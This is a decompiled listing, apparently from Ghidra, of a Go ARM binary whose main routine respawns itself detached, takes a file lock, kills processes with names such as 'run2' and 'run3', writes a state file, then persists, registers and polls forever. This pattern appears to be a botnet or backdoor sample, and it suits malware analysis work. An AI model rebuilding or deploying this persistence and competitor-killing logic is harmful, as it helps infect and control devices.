    syscall.rawSyscallNoError();
    *(undefined4 *)((int)register0x00000054 + -0x28) =
         *(undefined4 *)((int)register0x00000054 + -0x5c);
    os.executable();
    *(undefined4 *)((int)register0x00000054 + -0x20) =
         *(undefined4 *)((int)register0x00000054 + -0x6c);
    *(undefined4 *)((int)register0x00000054 + -0x3c) =
         *(undefined4 *)((int)register0x00000054 + -0x68);
    *(undefined4 *)((int)register0x00000054 + -0x6c) = DAT_0029f32c;
    *(undefined4 *)((int)register0x00000054 + -0x68) = 5;
    io_ioutil.ReadDir();
    if (*(int *)((int)register0x00000054 + -0x58) != 0) {
      return;
    }
    iVar1 = *(int *)((int)register0x00000054 + -100);
    *(int *)((int)register0x00000054 + -0x1c) = iVar1;
    iVar3 = *(int *)((int)register0x00000054 + -0x60);
    *(int *)((int)register0x00000054 + -0x38) = iVar3;
    iVar6 = 0;
    do {
      if (iVar3 <= iVar6) {
        return;
      }
      *(int *)((int)register0x00000054 + -0x2c) = iVar6;
      iVar3 = *(int *)(iVar1 + iVar6 * 8);
      *(int *)((int)register0x00000054 + -0x34) = iVar3;
      uVar9 = *(undefined4 *)(iVar1 + iVar6 * 8 + 4);
      *(undefined4 *)((int)register0x00000054 + -0x18) = uVar9;
      pcVar11 = *(code **)(iVar3 + 0x10);
      *(undefined4 *)((int)register0x00000054 + -0x6c) = uVar9;
      (*pcVar11)();
      if (*(char *)((int)register0x00000054 + -0x68) != '\0') {
        *(undefined4 *)((int)register0x00000054 + -0x6c) = DAT_0029f330;
        runtime.newobject();
        *(undefined4 *)((int)register0x00000054 + -4) =
             *(undefined4 *)((int)register0x00000054 + -0x68);
        *(undefined4 *)((int)register0x00000054 + -0x6c) = DAT_0029f334;
        runtime.newobject();
        *(undefined4 *)((int)register0x00000054 + -8) =
             *(undefined4 *)((int)register0x00000054 + -0x68);
        pcVar11 = *(code **)(*(int *)((int)register0x00000054 + -0x34) + 0x1c);
        *(undefined4 *)((int)register0x00000054 + -0x6c) =
             *(undefined4 *)((int)register0x00000054 + -0x18);
        (*pcVar11)();
        uVar9 = *(undefined4 *)((int)register0x00000054 + -0x68);
        *(undefined4 *)((int)register0x00000054 + -0x10) = 0;
        *(undefined4 *)((int)register0x00000054 + -0xc) = 0;
        *(undefined4 *)((int)register0x00000054 + -0x10) = DAT_0029f338;
        *(undefined4 *)((int)register0x00000054 + -0xc) =
             *(undefined4 *)((int)register0x00000054 + -4);
        puVar12 = *(undefined4 **)((int)register0x00000054 + -8);
        puVar12[1] = *(undefined4 *)((int)register0x00000054 + -100);
        if (*DAT_0029f33c != 0) {
          runtime.gcWriteBarrier2();
          *unaff_r8 = extraout_r1;
          unaff_r8[1] = *puVar12;
          uVar9 = extraout_r1;
        }
        *puVar12 = uVar9;
        *(undefined4 *)((int)register0x00000054 + -0x6c) = DAT_0029f340;
        *(undefined4 **)((int)register0x00000054 + -0x68) = puVar12;
        *(undefined4 *)((int)register0x00000054 + -100) = DAT_0029f344;
        *(undefined4 *)((int)register0x00000054 + -0x60) = 2;
        *(undefined1 **)((int)register0x00000054 + -0x5c) =
             (undefined1 *)((int)register0x00000054 + -0x10);
        *(undefined4 *)((int)register0x00000054 + -0x58) = 1;
        *(undefined4 *)((int)register0x00000054 + -0x54) = 1;
        fmt.Fscanf();
        if (((*(int *)((int)register0x00000054 + -0x4c) == 0) &&
            (*(int *)((int)register0x00000054 + -0x28) != **(int **)((int)register0x00000054 + -4)))
           && (**(int **)((int)register0x00000054 + -4) != 1)) {
          pcVar11 = *(code **)(*(int *)((int)register0x00000054 + -0x34) + 0x1c);
          *(undefined4 *)((int)register0x00000054 + -0x6c) =
               *(undefined4 *)((int)register0x00000054 + -0x18);
          (*pcVar11)();
          uVar9 = *(undefined4 *)((int)register0x00000054 + -0x68);
          uVar4 = *(undefined4 *)((int)register0x00000054 + -100);
          *(undefined4 *)((int)register0x00000054 + -0x6c) = 0;
          *(undefined4 *)((int)register0x00000054 + -0x68) = DAT_0029f348;
          *(undefined4 *)((int)register0x00000054 + -100) = 6;
          *(undefined4 *)((int)register0x00000054 + -0x60) = uVar9;
          *(undefined4 *)((int)register0x00000054 + -0x5c) = uVar4;
          *(undefined4 *)((int)register0x00000054 + -0x58) = DAT_0029f34c;
          *(undefined4 *)((int)register0x00000054 + -0x54) = 4;
          runtime.concatstring3();
          *(undefined4 *)((int)register0x00000054 + -0x6c) =
               *(undefined4 *)((int)register0x00000054 + -0x50);
          *(undefined4 *)((int)register0x00000054 + -0x68) =
               *(undefined4 *)((int)register0x00000054 + -0x4c);
          os.readlink();
          if (*(int *)((int)register0x00000054 + -0x5c) == 0) {
            *(undefined4 *)((int)register0x00000054 + -0x24) =
                 *(undefined4 *)((int)register0x00000054 + -100);
            *(undefined4 *)((int)register0x00000054 + -0x40) =
                 *(undefined4 *)((int)register0x00000054 + -0x60);
            *(undefined4 *)((int)register0x00000054 + -0x6c) =
                 *(undefined4 *)((int)register0x00000054 + -100);
            *(undefined4 *)((int)register0x00000054 + -0x68) =
                 *(undefined4 *)((int)register0x00000054 + -0x60);
            *(undefined4 *)((int)register0x00000054 + -100) = DAT_0029f350;
            *(undefined4 *)((int)register0x00000054 + -0x60) = 1;
            strings.LastIndex();
            iVar1 = *(int *)((int)register0x00000054 + -0x5c);
            if (iVar1 < 0) {
              iVar3 = *(int *)((int)register0x00000054 + -0x24);
              iVar1 = *(int *)((int)register0x00000054 + -0x40);
            }
            else {
              uVar7 = iVar1 + 1;
              uVar5 = *(uint *)((int)register0x00000054 + -0x40);
              uVar14 = uVar5 == uVar7;
              if (uVar5 < uVar7) goto LAB_0029f310;
              iVar3 = *(int *)((int)register0x00000054 + -0x24) +
                      (uVar7 & (int)(1 - (uVar5 - iVar1)) >> 0x1f);
              iVar1 = (uVar5 - iVar1) + -1;
            }
            *(int *)((int)register0x00000054 + -0x14) = iVar3;
            *(int *)((int)register0x00000054 + -0x30) = iVar1;
            *(undefined4 *)((int)register0x00000054 + -0x6c) =
                 *(undefined4 *)((int)register0x00000054 + -0x20);
            *(undefined4 *)((int)register0x00000054 + -0x68) =
                 *(undefined4 *)((int)register0x00000054 + -0x3c);
            *(undefined4 *)((int)register0x00000054 + -100) = DAT_0029f350;
            *(undefined4 *)((int)register0x00000054 + -0x60) = 1;
            strings.LastIndex();
            iVar1 = *(int *)((int)register0x00000054 + -0x5c);
            if (iVar1 < 0) {
              uVar5 = *(uint *)((int)register0x00000054 + -0x3c);
              iVar3 = *(int *)((int)register0x00000054 + -0x20);
              uVar7 = uVar5;
              iVar1 = iVar3;
            }
            else {
              uVar7 = iVar1 + 1;
              uVar5 = *(uint *)((int)register0x00000054 + -0x3c);
              uVar14 = uVar5 == uVar7;
              if (uVar5 < uVar7) goto LAB_0029f308;
              iVar3 = (uVar7 & (int)(1 - (uVar5 - iVar1)) >> 0x1f) +
                      *(int *)((int)register0x00000054 + -0x20);
              uVar7 = (uVar5 - iVar1) - 1;
              iVar1 = *(int *)((int)register0x00000054 + -0x20);
            }
            uVar10 = *(uint *)((int)register0x00000054 + -0x30);
            if (uVar7 == uVar10) {
              *(undefined4 *)((int)register0x00000054 + -0x6c) =
                   *(undefined4 *)((int)register0x00000054 + -0x14);
              *(int *)((int)register0x00000054 + -0x68) = iVar3;
              *(uint *)((int)register0x00000054 + -100) = uVar10;
              runtime.memequal();
              cVar15 = *(char *)((int)register0x00000054 + -0x60);
              uVar5 = *(uint *)((int)register0x00000054 + -0x3c);
              uVar10 = *(uint *)((int)register0x00000054 + -0x30);
              iVar1 = *(int *)((int)register0x00000054 + -0x20);
            }
            else {
              cVar15 = '\0';
            }
            if (cVar15 == '\0') {
              if (uVar10 == 1) {
                pcVar2 = *(char **)((int)register0x00000054 + -0x14);
                if (*pcVar2 == 'b') goto LAB_0029f1b0;
              }
              else {
                pcVar2 = *(char **)((int)register0x00000054 + -0x14);
              }
              if (((uVar10 == 3) && (*pcVar2 == 'b')) && ((pcVar2[1] == '.' && (pcVar2[2] == 'u'))))
              goto LAB_0029f1b0;
              if (uVar10 == 4) {
                if (((*pcVar2 == 'r') && (pcVar2[1] == 'u')) &&
                   ((pcVar2[2] == 'n' && (pcVar2[3] == '2')))) goto LAB_0029f1b0;
                if (((*pcVar2 != 'r') || (pcVar2[1] != 'u')) || (pcVar2[2] != 'n'))
                goto LAB_0029f20c;
                cVar15 = pcVar2[3] == '3';
              }
              else {
LAB_0029f20c:
                cVar15 = false;
              }
            }
            else {
LAB_0029f1b0:
              cVar15 = true;
            }
            uVar7 = *(uint *)((int)register0x00000054 + -0x40);
            if (uVar7 == uVar5) {
              *(char *)((int)register0x00000054 + -0x41) = cVar15;
              *(undefined4 *)((int)register0x00000054 + -0x6c) =
                   *(undefined4 *)((int)register0x00000054 + -0x24);
              *(int *)((int)register0x00000054 + -0x68) = iVar1;
              *(uint *)((int)register0x00000054 + -100) = uVar7;
              runtime.memequal();
              cVar8 = *(char *)((int)register0x00000054 + -0x60);
              uVar5 = *(uint *)((int)register0x00000054 + -0x3c);
              uVar7 = *(uint *)((int)register0x00000054 + -0x40);
              iVar1 = *(int *)((int)register0x00000054 + -0x20);
              cVar15 = *(char *)((int)register0x00000054 + -0x41);
            }
            else {
              cVar8 = '\0';
            }
            if ((cVar8 != '\0') || (cVar15 != '\0')) {
              if ((int)uVar7 < 5) {
                cVar15 = '\0';
              }
              else {
                *(undefined4 *)((int)register0x00000054 + -0x6c) =
                     *(undefined4 *)((int)register0x00000054 + -0x24);
                *(undefined4 *)((int)register0x00000054 + -0x68) = DAT_0029f354;
                *(undefined4 *)((int)register0x00000054 + -100) = 5;
                runtime.memequal();
                cVar15 = *(char *)((int)register0x00000054 + -0x60);
                uVar5 = *(uint *)((int)register0x00000054 + -0x3c);
                uVar7 = *(uint *)((int)register0x00000054 + -0x40);
                iVar1 = *(int *)((int)register0x00000054 + -0x20);
              }
              if (cVar15 == '\0') {
                if (uVar7 == uVar5) {
                  *(undefined4 *)((int)register0x00000054 + -0x6c) =
                       *(undefined4 *)((int)register0x00000054 + -0x24);
                  *(int *)((int)register0x00000054 + -0x68) = iVar1;
                  *(uint *)((int)register0x00000054 + -100) = uVar7;
                  runtime.memequal();
                  cVar15 = *(char *)((int)register0x00000054 + -0x60);
                  uVar5 = *(uint *)((int)register0x00000054 + -0x3c);
                }
                else {
                  cVar15 = '\0';
                }
                if (cVar15 == '\0') goto LAB_0029ee38;
              }
              *(undefined4 *)((int)register0x00000054 + -0x6c) =
                   **(undefined4 **)((int)register0x00000054 + -4);
              *(undefined4 *)((int)register0x00000054 + -0x68) = 9;
              syscall.Kill(9,uVar5);
            }
          }
        }
      }
LAB_0029ee38:
      iVar6 = *(int *)((int)register0x00000054 + -0x2c) + 1;
      iVar1 = *(int *)((int)register0x00000054 + -0x1c);
      iVar3 = *(int *)((int)register0x00000054 + -0x38);
    } while( true );
  }
  goto LAB_0029f31c;
LAB_0029f308:
  runtime.panicSliceB(uVar7);
  uVar7 = extraout_r2;
LAB_0029f310:
  param_1 = runtime.panicSliceB(uVar7);
  register0x00000054 = (BADSPACEBASE *)((int)register0x00000054 + -0x70);
  if ((bool)uVar14) {
    register0x00000054 = (BADSPACEBASE *)puVar13;
  }
LAB_0029f31c:
  unaff_lr = 0x29f324;
  param_1 = runtime.morestack_noctxt(param_1);
  goto code_r0x0029eda8;
}

// ---- main.acquireLock @ 0029f358 ----
void main.acquireLock(void)

{
  int unaff_r10;
  undefined1 in_stack_00000004;
  undefined4 local_c;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    runtime.morestack_noctxt();
  }
  main.stateDir();
  runtime.concatstring2();
  os.OpenFile();
  if (local_c == 0) {
    if (*(char *)(_DAT_00000009 + 0x34) != '\0') {
      internal_poll.pFD.SetBlocking();
    }
    syscall.Flock();
    return;
  }
  return;
}

// ---- main.main @ 0029f498 ----

void main.main(undefined4 param_1)

{
  uint uVar1;
  undefined4 uVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  int extraout_r2;
  int extraout_r2_00;
  int extraout_r3;
  int extraout_r3_00;
  int *unaff_r8;
  int unaff_r10;
  undefined1 *puVar6;
  undefined4 unaff_lr;
  bool bVar7;
  undefined8 uVar8;
  
  do {
    if (*(undefined1 **)(unaff_r10 + 8) < register0x00000054) {
      puVar6 = (undefined1 *)((int)register0x00000054 + -0x68);
      *(undefined4 *)((int)register0x00000054 + -0x68) = unaff_lr;
      *(undefined4 *)((int)register0x00000054 + -100) = DAT_0029f810;
      *(undefined4 *)((int)register0x00000054 + -0x60) = 5;
      os.Getenv();
      if ((*(int *)((int)register0x00000054 + -0x58) != 0) ||
         (os.executable(0), *(int *)((int)register0x00000054 + -0x5c) != 0)) goto LAB_0029f670;
      iVar5 = *DAT_0029f814;
      bVar7 = iVar5 == 1;
      if (iVar5 != 0) {
        iVar3 = *DAT_0029f818;
        *(uint *)((int)register0x00000054 + -0x5c) = *DAT_0029f81c + (1 - iVar3 >> 0x1f & 8U);
        *(int *)((int)register0x00000054 + -0x58) = iVar5 + -1;
        *(int *)((int)register0x00000054 + -0x54) = iVar3 + -1;
        os_exec.Command();
        *(undefined4 *)((int)register0x00000054 + -0x10) =
             *(undefined4 *)((int)register0x00000054 + -0x50);
        syscall.Environ();
        uVar1 = *(uint *)((int)register0x00000054 + -0x5c);
        uVar4 = *(int *)((int)register0x00000054 + -0x60) + 1;
        iVar5 = *(int *)((int)register0x00000054 + -100);
        if (uVar1 < uVar4) {
          *(uint *)((int)register0x00000054 + -0x60) = uVar4;
          *(undefined4 *)((int)register0x00000054 + -0x58) = 1;
          *(undefined4 *)((int)register0x00000054 + -0x54) = DAT_0029f820;
          runtime.growslice();
          iVar5 = *(int *)((int)register0x00000054 + -0x50);
          uVar4 = *(uint *)((int)register0x00000054 + -0x4c);
          uVar1 = *(uint *)((int)register0x00000054 + -0x48);
        }
        uVar8 = CONCAT44(uVar4,uVar1);
        iVar3 = uVar4 - 1;
        *(undefined4 *)(iVar5 + iVar3 * 8 + 4) = 7;
        if (*DAT_0029f824 != 0) {
          iVar5 = *(int *)(iVar5 + iVar3 * 8);
          uVar8 = runtime.gcWriteBarrier1();
          *unaff_r8 = iVar5;
          iVar5 = extraout_r2;
          iVar3 = extraout_r3;
        }
        *(undefined4 *)(iVar5 + iVar3 * 8) = DAT_0029f828;
        iVar3 = *(int *)((int)register0x00000054 + -0x10);
        *(int *)(iVar3 + 0x18) = (int)((ulonglong)uVar8 >> 0x20);
        *(int *)(iVar3 + 0x1c) = (int)uVar8;
        if (*DAT_0029f824 != 0) {
          runtime.gcWriteBarrier5();
          *unaff_r8 = extraout_r2_00;
          unaff_r8[1] = *(int *)(extraout_r3_00 + 0x14);
          unaff_r8[2] = *(int *)(extraout_r3_00 + 0x2c);
          unaff_r8[3] = *(int *)(extraout_r3_00 + 0x34);
          unaff_r8[4] = *(int *)(extraout_r3_00 + 0x3c);
          iVar5 = extraout_r2_00;
          iVar3 = extraout_r3_00;
        }
        *(int *)(iVar3 + 0x14) = iVar5;
        *(undefined4 *)(iVar3 + 0x28) = 0;
        *(undefined4 *)(iVar3 + 0x2c) = 0;
        *(undefined4 *)(iVar3 + 0x30) = 0;
        *(undefined4 *)(iVar3 + 0x34) = 0;
        *(undefined4 *)(iVar3 + 0x38) = 0;
        *(undefined4 *)(iVar3 + 0x3c) = 0;
        *(undefined4 *)((int)register0x00000054 + -100) = DAT_0029f82c;
        runtime.newobject();
        iVar5 = *(int *)((int)register0x00000054 + -0x60);
        *(undefined1 *)(iVar5 + 0xd) = 1;
        if (*DAT_0029f824 == 0) {
          iVar3 = *(int *)((int)register0x00000054 + -0x10);
        }
        else {
          iVar5 = runtime.gcWriteBarrier2();
          *unaff_r8 = iVar5;
          iVar3 = *(int *)((int)register0x00000054 + -0x10);
          unaff_r8[1] = *(int *)(iVar3 + 0x4c);
        }
        *(int *)(iVar3 + 0x4c) = iVar5;
        *(int *)((int)register0x00000054 + -100) = iVar3;
        os_exec.pCmd.Start();
        if (*(int *)((int)register0x00000054 + -0x60) == 0) {
          *(undefined4 *)((int)register0x00000054 + -100) = 0;
          os.Exit();
        }
LAB_0029f670:
        *(undefined4 *)((int)register0x00000054 + -100) = DAT_0029f810;
        *(undefined4 *)((int)register0x00000054 + -0x60) = 5;
        os.Getenv();
        if (*(int *)((int)register0x00000054 + -0x58) != 0) {
          main.acquireLock();
          if (*(char *)((int)register0x00000054 + -100) == '\0') {
            *(undefined4 *)((int)register0x00000054 + -100) = 0;
            os.Exit();
          }
          main.killOldInstances();
          main.stateDir();
          uVar2 = *(undefined4 *)((int)register0x00000054 + -100);
          *(undefined4 *)((int)register0x00000054 + -0xc) = uVar2;
          *(undefined4 *)((int)register0x00000054 + -0x18) =
               *(undefined4 *)((int)register0x00000054 + -0x60);
          *(undefined4 *)((int)register0x00000054 + -100) = 0x14;
          *(undefined4 *)((int)register0x00000054 + -0x60) = 0;
          *(undefined4 *)((int)register0x00000054 + -0x5c) = 0;
          *(undefined4 *)((int)register0x00000054 + -0x58) = 0;
          syscall.rawSyscallNoError(uVar2);
          *(undefined4 *)((int)register0x00000054 + -8) = 0;
          *(undefined4 *)((int)register0x00000054 + -4) = 0;
          *(undefined4 *)((int)register0x00000054 + -100) =
               *(undefined4 *)((int)register0x00000054 + -0x54);
          runtime.convT32();
          *(undefined4 *)((int)register0x00000054 + -8) = DAT_0029f830;
          *(undefined4 *)((int)register0x00000054 + -4) =
               *(undefined4 *)((int)register0x00000054 + -0x60);
          *(undefined4 *)((int)register0x00000054 + -100) = DAT_0029f834;
          *(undefined4 *)((int)register0x00000054 + -0x60) = 2;
          *(undefined1 **)((int)register0x00000054 + -0x5c) =
               (undefined1 *)((int)register0x00000054 + -8);
          *(undefined4 *)((int)register0x00000054 + -0x58) = 1;
          *(undefined4 *)((int)register0x00000054 + -0x54) = 1;
          fmt.Sprintf();
          *(undefined1 **)((int)register0x00000054 + -100) =
               (undefined1 *)((int)register0x00000054 + -0x40);
          *(undefined4 *)((int)register0x00000054 + -0x60) =
               *(undefined4 *)((int)register0x00000054 + -0x50);
          *(undefined4 *)((int)register0x00000054 + -0x5c) =
               *(undefined4 *)((int)register0x00000054 + -0x4c);
          runtime.stringtoslicebyte();
          *(undefined4 *)((int)register0x00000054 + -0x14) =
               *(undefined4 *)((int)register0x00000054 + -0x58);
          *(undefined4 *)((int)register0x00000054 + -0x20) =
               *(undefined4 *)((int)register0x00000054 + -0x54);
          *(undefined4 *)((int)register0x00000054 + -0x1c) =
               *(undefined4 *)((int)register0x00000054 + -0x50);
          *(undefined4 *)((int)register0x00000054 + -100) = 0;
          *(undefined4 *)((int)register0x00000054 + -0x60) =
               *(undefined4 *)((int)register0x00000054 + -0xc);
          *(undefined4 *)((int)register0x00000054 + -0x5c) =
               *(undefined4 *)((int)register0x00000054 + -0x18);
          *(undefined4 *)((int)register0x00000054 + -0x58) = DAT_0029f838;
          *(undefined4 *)((int)register0x00000054 + -0x54) = 8;
          runtime.concatstring2();
          *(undefined4 *)((int)register0x00000054 + -100) =
               *(undefined4 *)((int)register0x00000054 + -0x50);
          *(undefined4 *)((int)register0x00000054 + -0x60) =
               *(undefined4 *)((int)register0x00000054 + -0x4c);
          *(undefined4 *)((int)register0x00000054 + -0x5c) =
               *(undefined4 *)((int)register0x00000054 + -0x14);
          *(undefined4 *)((int)register0x00000054 + -0x58) =
               *(undefined4 *)((int)register0x00000054 + -0x20);
          *(undefined4 *)((int)register0x00000054 + -0x54) =
               *(undefined4 *)((int)register0x00000054 + -0x1c);
          *(undefined4 *)((int)register0x00000054 + -0x50) = 0x180;
          os.WriteFile();
        }
        main.persist();
        main.register();
        do {
          main.poll();
          *(undefined4 *)((int)register0x00000054 + -100) = DAT_0029f83c;
          *(undefined4 *)((int)register0x00000054 + -0x60) = 2;
          time.Sleep();
        } while( true );
      }
      param_1 = runtime.panicSliceB(1,0);
      register0x00000054 = (BADSPACEBASE *)((int)register0x00000054 + -0x68);
      if (bVar7) {
        register0x00000054 = (BADSPACEBASE *)puVar6;
      }
    }
    unaff_lr = 0x29f808;
    param_1 = runtime.morestack_noctxt(param_1);
  } while( true );
}
